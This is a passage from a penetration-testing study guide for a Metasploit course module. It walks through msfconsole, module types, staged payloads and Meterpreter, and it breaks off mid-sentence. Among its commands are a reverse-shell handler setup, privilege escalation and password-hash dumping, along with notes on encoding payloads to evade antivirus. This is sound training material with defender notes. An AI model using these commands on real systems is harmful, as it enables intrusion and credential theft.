# eJPT Study Guide: Module 4.3.1 The Metasploit Framework, Part 1

Source: INE eJPT course, module "4.3.1 Host & Network Penetration
Testing: The Metasploit Framework (MSF) - Part 1".

Order of blocks follows the order of the course screenshots, pages 1 to 27.
Module 4.1.1 covered Windows host attacks and 4.1.2 covered Linux host
attacks, both by hand. Module 4.2 covered network-based attacks. This
module does the same work through one framework, so you stop typing a
different tool for every step.

## 1. Module at a Glance

**Module name:** 4.3.1 Host and Network Penetration Testing: The
Metasploit Framework (MSF) - Part 1.

The course lists eight topics for this module: Introduction to The
Metasploit Framework, Metasploit Fundamentals, Information Gathering and
Enumeration With MSF, Vulnerability Scanning With MSF, Client-Side Attacks
With MSF, Host and Service Based Exploitation With MSF, Post Exploitation
With MSF, and Metasploit GUIs (Graphical User Interfaces). Part 1 covers
the first six in depth and touches the last two.

**Exam domains fed:**

- Host and Network Penetration Testing (35 percent): this is the module's
  home domain. MSF is the tool you will use to exploit a service, catch a
  shell, and reach a second subnet.
- Assessment Methodologies (25 percent): the phase model on page 6 and the
  PTES standard on page 5 are pure methodology. The exam asks you to work
  in order, and this module shows the order.
- Host and Network Auditing (25 percent): the auxiliary scanners in this
  module are the auditing tools. SMB shares, HTTP headers, MySQL users,
  and SMTP accounts are all audited from inside msfconsole.

**What the exam expects from this module:** you can start msfconsole, set
up the database, create a workspace, import or run a scan, pick the right
module for a port, set the options, run it, and read the result. The exam
does not ask you to write a module. It asks you to find the module, fill
in the blanks, and interpret the output.

**The 10 things to remember most:**

1. MSF is a framework, not one exploit. It has five module types: exploit,
   payload, encoder, NOP, and auxiliary.
2. A staged payload arrives in two parts: a small stager that calls back,
   then the stage. `windows/meterpreter/reverse_tcp` is staged.
3. Meterpreter runs in memory on the target. There is no file on disk for
   antivirus to find after it starts.
4. The database is PostgreSQL. Without it, `hosts`, `services`, `creds`,
   and `loot` stay empty.
5. `db_import` reads an Nmap XML file. `db_nmap` runs Nmap and imports the
   result in one step.
6. Workspaces separate one engagement from another. `workspace -a Name`
   creates one and switches to it.
7. `search` filters on `cve:`, `type:`, and `platform:`. The `-s` flag
   sorts and `-r` reverses the order.
8. `connect` is netcat inside msfconsole. It also follows any routes you
   have added, which plain netcat cannot do.
9. `msfvenom` builds the payload file. `multi/handler` catches it. Both
   must agree on payload name, LHOST, and LPORT.
10. Encoding changes the file signature, not the behaviour. `-i 10` runs
    ten encode passes and the file grows with each pass.

**Skill checklist (I can ...):**

- I can start msfconsole and say what the prompt tells me.
- I can name the five module types and give one example of each.
- I can tell a staged payload from a non-staged one.
- I can start PostgreSQL, initialise msfdb, and confirm with `db_status`.
- I can create a workspace and switch between workspaces.
- I can import an Nmap XML file and read `hosts` and `services`.
- I can run `db_nmap` and explain how it differs from `db_import`.
- I can use `search` with cve, type, and platform filters.
- I can use `connect` to grab a service banner.
- I can run an auxiliary scanner and read the `[+]` result lines.
- I can add a route with `autoroute` and scan a second subnet.
- I can brute force HTTP and MySQL logins with auxiliary modules.
- I can read `loot` and `creds` after a successful run.
- I can generate a payload with `msfvenom` and catch it with
  `multi/handler`.
- I can encode a payload and embed it in a template with `-x`.
- I can write a resource script and run it with `msfconsole -r`.
- I can exploit HFS, WinRM, and Apache Tomcat with MSF modules.
- I can deliver a payload to Windows with `certutil`.

> **REMEMBER:** Every technique in this guide is for authorized labs and
> legal practice only. Use it on systems you own or have written
> permission to test.

## 2. Big Picture Map

Where this module sits in the pentest flow:

```text
+-----------+   +-----------+   +------------+
| 1 Start   |-->| 2 Prepare |-->| 3 Gather   |
| msfconsole|   | db + ws   |   | scan/import|
+-----------+   +-----------+   +-----+------+
                                      |
      +-------------------------------+
      |
      v
+-----------+   +-----------+   +------------+
| 4 Enumerate|-->| 5 Exploit |-->| 6 Session  |
| auxiliary |   | module    |   | meterpreter|
+-----------+   +-----------+   +-----+------+
                                      |
      +-------------------------------+
      |
      v
+-----------+   +-----------+   +------------+
| 7 Post    |-->| 8 Pivot   |-->| 9 Report   |
| migrate   |   | autoroute |   | loot/creds |
+-----------+   +-----------+   +------------+
```

Steps 1 and 2 are setup. If the database is not connected, half the
commands in this module print nothing useful. Steps 3 and 4 are discovery:
you fill the database with hosts, ports, shares, and users. Step 5 is the
exploit. Step 6 is the session that proves it worked. Steps 7 to 9 are
what you do with the access.

The phases and the MSF parts that serve them:

| Phase | MSF part | What you get |
|---|---|---|
| Start | msfconsole | A prompt and a database connection |
| Prepare | workspace, db_import | Hosts and services stored |
| Enumerate | auxiliary modules | Ports, shares, users, versions |
| Exploit | exploit module plus payload | A session on the target |
| Post | Meterpreter, post modules | Files, hashes, routes |

**Where this module sits in the course.** Modules 4.1.1 and 4.1.2 attacked
a host you already had access to. Module 4.2 attacked the network between
hosts. This module is the framework that ties both together. Everything
you did by hand with nmap, smbclient, Hydra, and a manual reverse shell
has an MSF equivalent, and the exam expects you to know both routes.

Part 1 ends at the first service exploits: HFS, WinRM, and Apache Tomcat.
Part 2 continues from there with the rest of the exploitation and post
exploitation material.

## 3. Concept-by-Concept Guide

### 3.1 What the Metasploit Framework Is

**In one line:** MSF is an open-source framework that packs exploits,
payloads, and helper modules behind one console, so a whole penetration
test runs from one place.

**Theory in simple words.** The Metasploit Framework is an open-source
penetration testing and exploitation framework used by penetration testers
and security researchers worldwide. The course makes four claims about it,
and each one matters:

- It gives you the infrastructure to automate every stage of the
  penetration testing life cycle.
- It is used to develop and test exploits.
- It holds one of the world's largest databases of public, tested
  exploits.
- It is modular, so new functionality can be added with ease.

Analogy: a workshop with labelled drawers. One drawer holds lock picks,
one holds blank keys, one holds measuring tools. You do not forge the pick
yourself. You open the right drawer, take the tool, and use it. The
framework is the workshop. The modules are the drawers.

**How it works:**

1. You launch `msfconsole`. It loads the module tree and connects to the
   database.
2. You choose a module by its path, for example
   `exploit/windows/smb/ms17_010_eternalblue`.
3. You fill in the options: target address, target port, payload, and your
   own callback address.
4. You run the module. MSF opens the socket, sends the exploit, and
   handles the payload.
5. If the exploit works, you get a session: a shell or a Meterpreter
   channel.
6. You work inside the session, or you background it and keep scanning.

**Hands-on: start the console.**

`msfconsole` is the main interface to the framework. Everything in this
module happens inside it.

```bash
msfconsole
```

Sample output:

```text
[*] Starting the Metasploit Framework console...
```

How to read it:

- `[*]` is the information marker. MSF uses `[*]` for status, `[+]` for a
  success, `[-]` for a failure, and `[!]` for a warning. Learn the four
  markers and you can skim any output in seconds.
- The line confirms the console is loading. The full banner is not captured
  in the course notes, so it is not reproduced here.
- When loading finishes you get a prompt. `msf6 >` means version 6 with no
  module loaded. `msf5 >` means version 5. The number changes with the
  install, not with your work.

The prompt also tells you what is loaded. Compare these two:

```text
msf6 >
msf6 exploit(multi/handler) >
```

The second prompt means a module is selected and its options are live. If
you type `show options` at the bare prompt you get an error, because there
is no module to show.

**Useful variations:**

- `msfconsole -q` skips the banner and drops you at the prompt. Useful in
  a lab where you restart often. This flag is added context, not shown in
  the notes.
- `msfconsole -r script.rc` runs a resource script at startup. Covered in
  block 3.35.
- `exit` or `quit` leaves the console.

**Common mistakes and fixes:**

- Typing a Linux command at the MSF prompt. Fix: prefix it with `!`, as in
  `!ifconfig`, or open a second terminal.
- Assuming the version number is the module count. Fix: run `show exploits`
  to see how many modules you actually have.
- Closing the terminal and losing the session. Fix: background the session
  with `background` before you leave, then reconnect with `sessions -i`.

**Worked example.** You open a terminal, run `msfconsole`, and wait for the
prompt. It reads `msf6 >`. You type `show options` and get an error because
no module is loaded. You type `use multi/handler` and the prompt becomes
`msf6 exploit(multi/handler) >`. Now `show options` prints a table. The
prompt is your state indicator: it always tells you whether a module is
loaded and which one.

**Lab question angle:** "What is the Metasploit Framework?" Answer: an
open-source exploitation framework with a modular design that automates
the stages of a penetration test and holds a large database of tested
exploits. "What does the prompt `msf6 exploit(multi/handler) >` tell you?"
Answer: version 6, and the module `multi/handler` is currently loaded.

**Why it works and how defenders stop it:** MSF is public, so defenders
know every module in it. Detection is therefore about behaviour, not
secrecy: exploit traffic on the wire, a new service process, a payload
calling out to an unknown address. Defenders stop it with patching,
network segmentation, egress filtering, and endpoint detection that
watches process behaviour rather than file names.

**Memory aid:** MSF is the workshop, modules are the drawers, and the
prompt is the label on the drawer you have open.

### 3.2 Other MSF Interfaces: msfcli and Armitage

**In one line:** msfcli was the old scripting interface and Armitage is a
graphical front end, and both sit on top of the same framework you drive
from msfconsole.

**Theory in simple words.** The course names three interfaces in the
architecture diagram: MSFconsole, MSFcli, and Armitage. Two of them need a
short explanation because you will meet them in older material.

MSFcli was a command line utility used to build automation scripts around
Metasploit modules. It could take output from another tool, feed it in,
and pass its own output onward. The course states plainly that MSFcli was
discontinued in 2015, and that the same functionality is available through
MSFconsole today.

Armitage is a free Java-based graphical front end for the Metasploit
Framework. It simplifies network discovery, exploitation, and post
exploitation by drawing hosts as nodes and letting you right-click them.
The screenshot on page 2 shows a graph view with three hosts,
192.168.1.201, 192.168.1.205, and 192.168.1.204, each with a session
label.

Analogy: msfconsole is a manual gearbox, Armitage is an automatic. Same
engine, different amount of work from you. The automatic is easier to
learn on and worse when you need exact control.

**How it works:**

1. All three interfaces talk to the same core libraries.
2. MSFconsole gives you the full command set and every option.
3. MSFcli gave you a single command line per module, which suited shell
   scripts and pipelines.
4. Armitage wraps the console in a GUI and adds a graph view of hosts and
   sessions.
5. Anything Armitage does, you can do from msfconsole. The reverse is not
   true.

**Hands-on: the modern replacement for msfcli.**

Because msfcli is gone, the equivalent is a console one-liner with `-x`.
This is added context: the notes explain that the functionality moved to
MSFconsole but do not show the syntax.

```bash
msfconsole -q -x "use auxiliary/scanner/smb/smb_version; \
  set RHOSTS 10.4.22.173; run; exit"
```

Part by part:

- `msfconsole` is the program.
- `-q` suppresses the banner so the output is only the module result.
- `-x` takes a string of console commands and runs them in order.
- `use auxiliary/scanner/smb/smb_version` selects the module.
- `set RHOSTS 10.4.22.173` sets the target.
- `run` executes the module.
- `exit` closes the console so the shell gets control back.
- The semicolons separate the commands inside the quoted string.

How to read it: the output is the same as if you had typed each line by
hand. The advantage is that you can put the whole line in a shell script
and run it against a list of hosts.

For Armitage, the launch command is `armitage`. It starts the GUI and asks
whether to start the database and a Metasploit RPC service. That command
is also added context; the notes only describe the tool.

**Useful variations:**

- Run a resource script instead of an inline string:
  `msfconsole -q -r handler.rc`. Covered in block 3.35.
- Keep the console open after the commands: drop the `exit`.
- Send output to a file: append `> scan.log` to the shell command.

**Common mistakes and fixes:**

- Following an old tutorial that uses `msfcli`. Fix: translate each `msfcli`
  flag into a `set` command inside `-x`.
- Expecting Armitage to add exploits. Fix: it is a front end. The module
  list is the same.
- Forgetting `-q` in a script, then parsing banner text as results. Fix:
  always use `-q` when a script reads the output.

**Worked example.** You need to check SMB versions on twenty hosts and you
do not want to type twenty times. You write one `msfconsole -q -x` line
with `RHOSTS` set to the whole subnet, run it once, and read the `[+]`
lines. That is exactly the job msfcli used to do, done with the tool that
replaced it.

**Lab question angle:** "What replaced msfcli?" Answer: MSFconsole, which
can run the same commands through `-x` or a resource script. "What is
Armitage?" Answer: a free Java-based GUI front end for MSF that simplifies
discovery, exploitation, and post exploitation.

**Why it works and how defenders stop it:** a GUI changes nothing on the
wire. The packets are identical to console-driven ones. Defenders cannot
detect the interface, only the traffic and the process behaviour, so the
same controls apply.

**Memory aid:** msfcli is retired, Armitage is a picture of the same
engine, msfconsole is the engine.

### 3.3 MSF Architecture

**In one line:** MSF is layered: interfaces on top, libraries in the
middle, modules at the bottom, and the libraries are what let a module run
without you writing the socket code.

**Theory in simple words.** The architecture diagram on page 3 splits the
framework into four parts.

```text
INTERFACES                    LIBRARIES
  MSFconsole
  MSFcli                      Rex
  Armitage                    MSF Core
                              MSF Base

TOOLS    ------------------>  Rex
PLUGINS  ------------------>  MSF Base
  Web

MODULES
  EXPLOIT  PAYLOAD  ENCODER  NOP  AUXILIARY
```

The course adds two sentences that explain the whole picture:

- A module is a piece of code that can be used by MSF.
- The MSF libraries execute modules without you having to write the code
  needed to execute them.

Analogy: a kitchen. The interfaces are the order window. The libraries are
the kitchen itself, with its ovens and knives already installed. The
modules are the recipes. You pick a recipe and the kitchen does the
cooking. You never build an oven.

**How it works:**

1. You type a command in an interface, usually msfconsole.
2. The interface passes the request to MSF Core.
3. MSF Core loads the module file and reads its metadata: name, options,
   targets, payloads.
4. MSF Base and Rex provide the shared plumbing: sockets, encoders,
   protocol handling, logging.
5. The module runs using that plumbing.
6. Results come back up the same path and print in the console.

The two arrows in the diagram are worth remembering. Tools reach Rex
directly, which is why a tool like `nmap` can be wrapped by `db_nmap`.
Plugins reach MSF Base, which is why a plugin such as `db_autopwn` can add
new console commands.

**Hands-on: load a module and watch the layers work.**

`use` is the command that loads a module into the current session.

```bash
msfconsole
use multi/handler
```

Sample output:

```text
msf6 > use multi/handler
[*] Using configured payload generic/shell_reverse_tcp
```

How to read it:

- `use multi/handler` loads the handler module. The short path works
  because MSF resolves it against the module tree.
- The `[*]` line tells you a default payload was already selected for you.
  That is MSF Base filling in a sensible default so the module is runnable.
- The prompt changes to `msf6 exploit(multi/handler) >`, which confirms the
  module is loaded and its options are live.

**Useful variations:**

- Full path: `use exploit/multi/handler`. Same module, explicit path.
- Load and show options in one line: `use multi/handler; show options`.
- Go back to no module: `back`.
- See the file behind the module: `info multi/handler` prints the path.

**Common mistakes and fixes:**

- Typing a partial name that matches several modules. Fix: MSF tells you
  the matches. Retype the full path.
- Editing a module file to change a default. Fix: use `set` or a resource
  script. Editing the installed file breaks on the next update.
- Wondering why a module will not run. Fix: `show options` marks required
  fields with `yes`. Fill every `yes` field that is blank.

**Worked example.** You type `use multi/handler`. The console answers with
the default payload line and the prompt changes. You now know three things
at once: the module exists, it loaded, and it already has a payload. That
is the architecture in action. The interface took your command, the core
resolved the path, and the base supplied a default.

**Lab question angle:** "What does the MSF library layer do?" Answer: it
executes modules and provides the shared code, so a module author writes
only the exploit logic. "What are the five module types?" Answer: exploit,
payload, encoder, NOP, and auxiliary.

**Why it works and how defenders stop it:** the layered design is why MSF
modules all behave the same way, which is also why they are easy to
fingerprint. Defenders use that: known exploit traffic, known payload
stubs, and known callback patterns all have signatures.

**Memory aid:** Interfaces talk, libraries work, modules are the recipes.

### 3.4 MSF Module Types

**In one line:** MSF has five module types, and knowing which type you need
is the first decision before you touch any option.

**Theory in simple words.** The course defines each type in one sentence.
Learn these five definitions exactly, because exam questions use the same
wording.

- **Exploit:** a module that takes advantage of a vulnerability and is
  typically paired with a payload.
- **Payload:** code delivered by MSF and remotely executed on the target
  after successful exploitation. A reverse shell is the standard example:
  it starts a connection from the target back to the attacker.
- **Encoder:** used to encode payloads to avoid antivirus detection. The
  course names `shikata_ga_nai` as the encoder for Windows payloads.
- **NOP:** used to keep payload sizes consistent and to keep a payload
  stable when it executes.
- **Auxiliary:** a module that performs extra functionality such as port
  scanning and enumeration.

Analogy: a burglary kit. The exploit is the tool that opens the lock. The
payload is what you carry in afterwards. The encoder is the bag that makes
the tool look ordinary. The NOP is the padding that keeps the tool from
rattling. The auxiliary is the torch you use to look through the window
before you start.

**How it works:**

1. You find a service and a version, for example Apache Tomcat 8.5.19.
2. You search for a module of type `exploit` that matches.
3. You load it and pick a payload of the right type for the target
   operating system.
4. Optionally you add an encoder and a NOP generator.
5. You run it. The exploit delivers the payload, and the payload gives you
   the session.
6. Separately, you use `auxiliary` modules for the scanning and
   enumeration that led you here.

**Hands-on: read the module type from the prompt.**

The prompt is the cheapest place to see a module type. It always follows
the same shape: version, then the type in brackets, then the module path.

```text
msf5 > use auxiliary/scanner/smb/smb_enumshares
msf5 auxiliary(scanner/smb/smb_enumshares) >
```

How to read it:

- `msf5` is the version.
- `auxiliary` is the module type. It appears the moment the module loads.
- `(scanner/smb/smb_enumshares)` is the path inside the auxiliary tree.
- The capture on page 14 begins at this prompt, so the `use` line above it
  is the command that produces it.

The four prompts captured in this module cover the types you will use most:

| Prompt | Type | Meaning |
|---|---|---|
| `msf6 >` | none | No module loaded |
| `msf5 auxiliary(scanner/portscan/tcp) >` | auxiliary | A scanner is loaded |
| `msf5 exploit(unix/webapp/xoda_file_upload) >` | exploit | Exploit loaded |
| `msf6 exploit(multi/handler) >` | exploit | The handler is loaded |

A payload, encoder, or NOP never gets its own prompt. You select them as
options inside an exploit or a handler, which is why the prompt only ever
shows `exploit` or `auxiliary`.

**Useful variations:**

- `info <module path>` without loading it first.
- `show exploits` lists every exploit module.
- `show auxiliary` lists every auxiliary module.
- `show payloads` inside an exploit lists the payloads that fit it.

**Common mistakes and fixes:**

- Using an exploit module when an auxiliary module would do. Fix: if you
  only want information, use `auxiliary`. It is safer and quieter.
- Ignoring `Rank`. Fix: a `Manual` rank means the module needs extra steps
  and often fails unattended. Prefer `Excellent` or `Great` when you have
  a choice.
- Reading the prompt as decoration. Fix: it tells you the type and the
  path. Check it before you set options, because the options differ by
  type.

**Worked example.** You find port 3306 open with MySQL 5.5.61. You run
`search type:auxiliary mysql` and pick `mysql_enum` to read the version,
users, and privileges. Only later, if you need code execution, do you look
for an exploit module. Choosing the type first saves you from firing an
exploit at a service you have not finished enumerating.

**Lab question angle:** "Which module type would you use to scan ports?"
Answer: auxiliary. "What is the difference between an exploit and a
payload?" Answer: the exploit takes advantage of the vulnerability, the
payload is the code that runs after it succeeds.

**Why it works and how defenders stop it:** the five types are a
convenience for the attacker, not a weakness in the target. Defenders
benefit from the same split: they can watch for scanning (auxiliary),
exploitation (exploit), and post-exploitation (payload) as three different
behaviours with three different detections.

**Memory aid:** Exploit opens, payload enters, encoder disguises, NOP
pads, auxiliary looks around.

### 3.5 Payload Types: Staged and Non-Staged

**In one line:** a non-staged payload arrives in one piece, a staged
payload arrives in two, and the two-part version is what lets a tiny
stager pull a large Meterpreter into memory.

**Theory in simple words.** The course gives two definitions and then
splits the second one again.

- **Non-staged payload:** sent to the target as is, together with the
  exploit. One packet sequence, one file, done.
- **Staged payload:** sent in two parts. The first part is the stager. It
  establishes a reverse connection to the attacker, downloads the second
  part, and executes it.

Then the two components:

- **Stagers:** used to establish a stable communication channel between
  attacker and target, after which a stage payload is downloaded and
  executed.
- **Stage:** the payload components downloaded by the stager.

Analogy: moving house. Non-staged is hiring one large van and driving
everything in a single trip. Staged is sending a courier first with a key
and an address, then having the furniture delivered once the door is open.
The courier is small and gets through. The furniture is large and needs
the door open first.

**How it works:**

1. You pick an exploit and a payload.
2. For a staged payload, MSF sends the stager first. It is small, often a
   few hundred bytes.
3. The stager connects back to your handler and asks for the stage.
4. Your handler sends the stage, which is much larger.
5. The stager loads the stage into memory and runs it.
6. You get the full session, for example Meterpreter.

The size difference is the whole point. A stager has to fit inside the
space the exploit gives you. The stage does not, because it travels over
the connection the stager already opened.

**Hands-on: select a staged payload and watch the stage transfer.**

`set payload` chooses the payload for the loaded exploit. `run` starts it.

```bash
msfconsole
use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST 10.10.10.5
set LPORT 1234
run
```

Sample output:

```text
[*] Started reverse TCP handler on 10.10.10.5:1234
[*] Sending stage (175174 bytes) to 10.10.10.7
[*] Meterpreter session 1 opened (10.10.10.5:1234 -> 10.10.10.7:49225)
```

How to read it:

- `Started reverse TCP handler` means your listener is up and waiting.
- `Sending stage (175174 bytes)` is the proof that this is a staged
  payload. The 175174 bytes are the stage being pushed after the stager
  called home.
- `Meterpreter session 1 opened` gives you the session number and the full
  socket pair. Left of the arrow is you, right of the arrow is the target.
- The target chose port 49225 for its side. That is normal: the target
  picks a random high port for the outbound connection.

**Useful variations:**

- Non-staged equivalent: `set payload windows/meterpreter_reverse_tcp`.
  Note the underscore instead of the slash after `meterpreter`. This naming
  rule is added context; the notes define the two types but do not print
  both names side by side.
- Staged shell instead of Meterpreter: `windows/shell/reverse_tcp`.
- Non-staged shell: `windows/shell_reverse_tcp`.
- List what fits the current exploit: `show payloads`.

**Common mistakes and fixes:**

- Mixing the two names up. Fix: read the separator. A slash after the
  platform word means staged, an underscore means non-staged.
- Setting `LHOST` to `127.0.0.1`. Fix: use the address the target can
  reach, usually your lab interface address.
- Forgetting that the handler must match the payload exactly. Fix: copy
  the payload name from the exploit into the handler. One character wrong
  and the stage never arrives.

**Worked example.** You generate a staged Windows payload, run it on the
Windows 7 host, and watch the handler print `Sending stage (175174 bytes)`.
The session opens. If you had used the non-staged name instead, the same
handler would have received a single large connection with no stage line.
The stage line is your quick check that you picked the staged variant.

**Lab question angle:** "What is the difference between a stager and a
stage?" Answer: the stager establishes the connection and downloads the
stage, and the stage is the payload component that the stager downloads
and runs. "Which payload type sends everything at once?" Answer:
non-staged.

**Why it works and how defenders stop it:** a stager is small and often
looks like ordinary traffic, which is why it gets through. The stage is
large and has a recognisable structure, which is why network detection
focuses on the download that follows. Defenders watch for a small process
making an outbound connection and then receiving a large blob.

**Memory aid:** Stager knocks, stage moves in.

### 3.6 Meterpreter

**In one line:** Meterpreter is a payload that runs inside the memory of a
process on the target, so it leaves no file on disk and gives you a command
interpreter over an encrypted channel.

**Theory in simple words.** The course describes Meterpreter as an advanced
multi-functional payload executed in memory on the target system, which
makes it difficult to detect. It communicates over a stager socket and
gives the attacker an interactive command interpreter that can run system
commands, navigate the file system, log keystrokes, and much more.

Three parts of that sentence carry the weight:

- **In memory.** The payload is injected into a running process. Nothing is
  written to disk after the initial launch, so a file scan finds nothing.
- **Over a stager socket.** The connection was opened by the stager. All
  Meterpreter commands travel inside that existing channel.
- **Interactive command interpreter.** You get a prompt with its own
  commands, not a Windows or Linux shell. `sysinfo` and `migrate` are
  Meterpreter commands, not operating system commands.

Analogy: a guest who moves into a room in your house and never uses the
front door again. They live inside a room that already exists, so the
building's visitor log never shows them arriving.

**How it works:**

1. The stager runs on the target and calls back to your handler.
2. The handler sends the Meterpreter stage.
3. The stage loads into memory and injects itself into a process.
4. Meterpreter opens its own command channel over the same socket.
5. You type Meterpreter commands. Each one is sent to the target, executed
   there, and the result comes back.
6. You can migrate into another process to survive the original process
   closing.

**Hands-on: read the target with `sysinfo`.**

`sysinfo` is the first command to run in any Meterpreter session. It tells
you what you have landed on.

```text
meterpreter > sysinfo
```

Sample output:

```text
Computer        : WIN7-PC
OS              : Windows 7 (6.1 Build 7601, Service Pack 1).
Architecture    : x64
System Language : en_US
Domain          : WORKGROUP
Logged On Users : 5
Meterpreter     : x86/windows
```

How to read it:

- `Computer` is the hostname. Write it down. It is often the answer to a
  "which machine" question.
- `OS` gives the exact build. `7601` and `Service Pack 1` mean Windows 7
  SP1, which tells you which local exploits are worth trying.
- `Architecture : x64` is the operating system. `Meterpreter :
  x86/windows` is the payload. They differ here because the payload was
  generated as 32-bit. A 32-bit payload runs fine on a 64-bit system, but
  some post modules behave differently.
- `Domain : WORKGROUP` means the host is not domain joined. That changes
  which credential attacks make sense.
- `Logged On Users : 5` tells you other people are using the machine. Be
  careful with anything disruptive.

**Useful variations:**

- `getuid` shows the account the session runs as. `NT AUTHORITY\SYSTEM`
  means you already have the highest local privilege.
- `getsystem` tries to elevate to SYSTEM.
- `ps` lists processes. `migrate <pid>` moves into one.
- `hashdump` dumps local password hashes. Needs SYSTEM.
- `shell` drops you into a normal operating system shell. `exit` returns
  to Meterpreter.
- `background` puts the session aside so you can keep working in the
  console.

**Common mistakes and fixes:**

- Running `sysinfo` in a plain shell session. Fix: `sysinfo` is a
  Meterpreter command. In a shell session use `systeminfo` on Windows or
  `uname -a` on Linux.
- Migrating into a process that is about to close. Fix: migrate into a
  long-lived process such as `explorer.exe` or `lsass.exe`, and check the
  process owner first.
- Assuming in-memory means invisible. Fix: Meterpreter is hard to find on
  disk, not impossible to find in memory. Behaviour monitoring still sees
  it.

**Worked example.** Your handler catches a session. You run `sysinfo` and
see Windows 7 SP1 x64 with an x86 Meterpreter. You run `getuid` and see a
normal user account. You run `getsystem` and it succeeds. Now `hashdump`
works, and you have local credentials to reuse. That is the standard first
minute in a Meterpreter session.

**Lab question angle:** "Why is Meterpreter hard to detect?" Answer: it
runs in memory inside an existing process and writes nothing to disk.
"What command shows the target operating system?" Answer: `sysinfo`.

**Why it works and how defenders stop it:** in-memory execution defeats
file scanning, so defenders moved to behaviour. They watch for a process
making an outbound connection it should not make, for process injection,
and for credential access calls. Endpoint detection and response tools
catch Meterpreter by what it does, not by what it is called.

**Memory aid:** Meterpreter lives in memory, talks over the stager socket,
and answers to its own commands.

### 3.7 Module Locations and PTES

**In one line:** MSF keeps its modules in one system directory and your own
modules in a user directory, and PTES is the methodology that tells you
which module to reach for at which stage.

**Theory in simple words.** Two separate ideas share page 5.

First, where modules live. On Linux systems MSF stores its modules under
`/usr/share/metasploit-framework/modules`. Modules you write or install
yourself go under `~/.msf4/modules`. The second path is per user, so it
survives a package update and does not need root.

Second, PTES. The Penetration Testing Execution Standard is a penetration
testing methodology developed by a team of information security
practitioners to address the need for a comprehensive and up-to-date
standard. It is a published process, not a tool.

Analogy: the module directories are a library's shelves, system shelves
and your own desk. PTES is the reading list that tells you which shelf to
visit for which question.

**How it works:**

1. MSF builds its module tree at startup by scanning both directories.
2. System modules come from the package. User modules come from you.
3. A user module with the same path as a system module takes precedence.
4. PTES gives the order of work: pre-engagement, intelligence gathering,
   threat modelling, vulnerability analysis, exploitation, post
   exploitation, and reporting.
5. Each PTES stage maps to a module type, which is the table in block 3.8.

**Hands-on: look at the install tree.**

The notes prove four subdirectories of the install by printing paths from
them. Listing the parent shows all four in one view.

```bash
ls /usr/share/metasploit-framework/
```

How to read it. The notes capture these paths, so these directories exist:

- `modules/` holds the module tree, as stated on page 5.
- `plugins/` holds plugins. Page 18 copies `db_autopwn.rb` into it.
- `data/wordlists/` holds the wordlists the login modules use by default.
  Page 15 shows `http_default_pass.txt` and `http_default_users.txt` there.
- `data/wmap/` holds the web scanner dictionaries. Page 14 shows
  `wmap_dirs.txt` and `wmap_files.txt` there.

The full listing itself is not captured in the notes, so it is not
reproduced. What matters is the shape: modules, plugins, and data sit side
by side under one prefix.

**Useful variations:**

- `ls /usr/share/metasploit-framework/modules/exploits/` to see the
  exploit tree by platform.
- `ls ~/.msf4/modules/` to see your own modules. The directory may not
  exist until you create it.
- `mkdir -p ~/.msf4/modules/exploits/custom` then drop a module in and
  restart the console.

**Common mistakes and fixes:**

- Editing a system module to change a default. Fix: copy it to
  `~/.msf4/modules` with the same relative path and edit the copy.
- Creating the user directory with the wrong case. Fix: it is `.msf4`, all
  lowercase, with a leading dot.
- Expecting a new module to appear without a reload. Fix: run `reload_all`
  or restart the console.

**Worked example.** You download a community module and copy it to
`/usr/share/metasploit-framework/modules/exploits/linux/http/`. You restart
the console and `search` finds it. Later you update the package and the
module disappears, because the package manager replaced the directory. The
lesson is the one the course implies: put your own work in `~/.msf4`.

**Lab question angle:** "Where are user modules stored?" Answer:
`~/.msf4/modules`. "What is PTES?" Answer: the Penetration Testing
Execution Standard, a methodology built by practitioners to give
penetration testing a comprehensive and current standard.

**Why it works and how defenders stop it:** a predictable directory layout
is convenience for the attacker and intelligence for the defender. An
intrusion detection rule can watch for a process reading the MSF module
tree, which is a strong hint that a framework is running on that host.

**Memory aid:** System modules in `/usr/share`, your modules in `~/.msf4`,
and PTES is the order of work.

### 3.8 Penetration Testing Phases and the Modules That Serve Them

**In one line:** every phase of a penetration test has a matching MSF
component, and the table on page 6 is the map.

**Theory in simple words.** The course draws a circular diagram of the
phases in a typical penetration test and then tabulates which MSF parts
serve each phase. The circle matters because a real test loops: you find
something during post exploitation that sends you back to enumeration.

The table, exactly as printed:

| Phase | Modules / tools used |
|---|---|
| Information Gathering & Enumeration | Auxiliary Modules |
| Vulnerability Scanning | Auxiliary Modules, Nessus |
| Exploitation | Exploit Modules & Payloads |
| Post Exploitation | Meterpreter |
| Privilege Escalation | Post Exploitation Modules, Meterpreter |
| Maintaining Persistent Access | Post Exploitation Modules, Persistence |

Analogy: a restaurant kitchen during service. One station preps
ingredients, one cooks, one plates, one washes up. Each station has its own
tools and nobody carries a frying pan to the prep bench. The phases are the
stations and the module types are the tools.

**How it works:**

1. Information gathering and enumeration use auxiliary modules. These
   modules only read.
2. Vulnerability scanning also uses auxiliary modules, plus an external
   scanner such as Nessus when the engagement allows it.
3. Exploitation uses an exploit module paired with a payload.
4. Post exploitation uses Meterpreter, because it gives you the commands
   you need on the target.
5. Privilege escalation uses post exploitation modules and Meterpreter
   commands such as `getsystem`.
6. Maintaining persistent access uses post exploitation modules and the
   persistence scripts.

**Hands-on: pick a module by phase.**

`use` with a full path is the clearest way to show which phase you are in.

```text
msf5 auxiliary(scanner/portscan/tcp) > run
```

Sample output:

```text
[+] 192.113.124.3: - 192.113.124.3:22 - TCP OPEN
[+] 192.113.124.3: - 192.113.124.3:21 - TCP OPEN
[+] 192.113.124.3: - 192.113.124.3:80 - TCP OPEN
```

How to read it:

- The prompt says `auxiliary(scanner/portscan/tcp)`. The word `auxiliary`
  is the phase: this is enumeration, not exploitation.
- Each `[+]` line is a confirmed open port. The format repeats the host
  twice, once as the scan target and once as the result host.
- Three ports open: 22 for SSH, 21 for FTP, 80 for HTTP. That is your
  enumeration result and it feeds the next phase.

**Useful variations:**

- Enumeration: `use auxiliary/scanner/smb/smb_enumshares`.
- Exploitation: `use exploit/windows/smb/ms17_010_eternalblue`.
- Post exploitation: `use post/windows/gather/hashdump`.
- Privilege escalation: `use post/multi/recon/local_exploit_suggester`.

**Common mistakes and fixes:**

- Jumping to exploitation before enumeration finishes. Fix: finish the
  table. Every open port needs a version and, where possible, a name.
- Using an exploit module to answer an information question. Fix: if you
  only need to know, use auxiliary. It is quieter and less likely to crash
  the service.
- Treating the phases as strictly linear. Fix: expect to loop. A hash found
  in post exploitation sends you back to enumeration on another host.

**Worked example.** You scan and find 21, 22, and 80 open on
